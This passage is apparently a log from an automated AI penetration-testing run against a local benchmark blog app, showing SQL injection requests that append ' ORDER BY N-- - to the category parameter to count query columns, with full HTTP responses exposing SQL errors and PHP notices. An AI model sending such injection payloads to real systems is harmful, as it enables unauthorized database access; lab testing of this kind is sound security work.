<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    Error in query: Unknown column '3' in 'order clause'

--- Request #4 ---
URL: http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+4--+-
Path: /index.php?category=Nature%27+ORDER+BY+4--+-
HTTPS: false
Status: 200
Size: 1373 bytes
Duration: 9ms
request #4 packet (preview):
GET /index.php?category=Nature%27+ORDER+BY+4--+- HTTP/1.1
Host: 127.0.0.1:32949
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-3792612833.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 05:30:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1373


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    Error in query: Unknown column '4' in 'order clause'

--- Request #5 ---
URL: http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+5--+-
Path: /index.php?category=Nature%27+ORDER+BY+5--+-
HTTPS: false
Status: 200
Size: 1373 bytes
Duration: 9ms
request #5 packet (preview):
GET /index.php?category=Nature%27+ORDER+BY+5--+- HTTP/1.1
Host: 127.0.0.1:32949
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-3112318701.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 05:30:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1373


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    Error in query: Unknown column '5' in 'order clause'

--- Request #6 ---
URL: http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+6--+-
Path: /index.php?category=Nature%27+ORDER+BY+6--+-
HTTPS: false
Status: 200
Size: 1373 bytes
Duration: 10ms
request #6 packet (preview):
GET /index.php?category=Nature%27+ORDER+BY+6--+- HTTP/1.1
Host: 127.0.0.1:32949
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-3295826537.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 05:30:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1373


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    Error in query: Unknown column '6' in 'order clause'

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /index.php?category=Nature%27+ORDER+BY+1--+- | 200 | 1402 | 11ms | 
2 | /index.php?category=Nature%27+ORDER+BY+2--+- | 200 | 1373 | 7ms | 
3 | /index.php?category=Nature%27+ORDER+BY+3--+- | 200 | 1373 | 7ms | 
4 | /index.php?category=Nature%27+ORDER+BY+4--+- | 200 | 1373 | 9ms | 
5 | /index.php?category=Nature%27+ORDER+BY+5--+- | 200 | 1373 | 9ms | 
6 | /index.php?category=Nature%27+ORDER+BY+6--+- | 200 | 1373 | 10ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[200:6]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/20_session_20261201_b4f3e/task_react-http12700132949it_is_hard_to_s-3MrJo6wc/tool_calls/6_do_http_request_order_by_column_count/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/20_session_20261201_b4f3e/task_react-http12700132949it_is_hard_to_s-3MrJo6wc/tool_calls/6_do_http_request_order_by_column_count/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/20_session_20261201_b4f3e/task_react-http12700132949it_is_hard_to_s-3MrJo6wc/tool_calls/6_do_http_request_order_by_column_count/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/20_session_20261201_b4f3e/task_react-http12700132949it_is_hard_to_s-3MrJo6wc/tool_calls/6_do_http_request_order_by_column_count/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/20_session_20261201_b4f3e/task_react-http12700132949it_is_hard_to_s-3MrJo6wc/tool_calls/6_do_http_request_order_by_column_count/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/20_session_20261201_b4f3e/task_react-http12700132949it_is_hard_to_s-3MrJo6wc/tool_calls/6_do_http_request_order_by_column_count/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/20_session_20261201_b4f3e/task_react-http12700132949it_is_hard_to_s-3MrJo6wc/tool_calls/6_do_http_request_order_by_column_count/manifest.json)
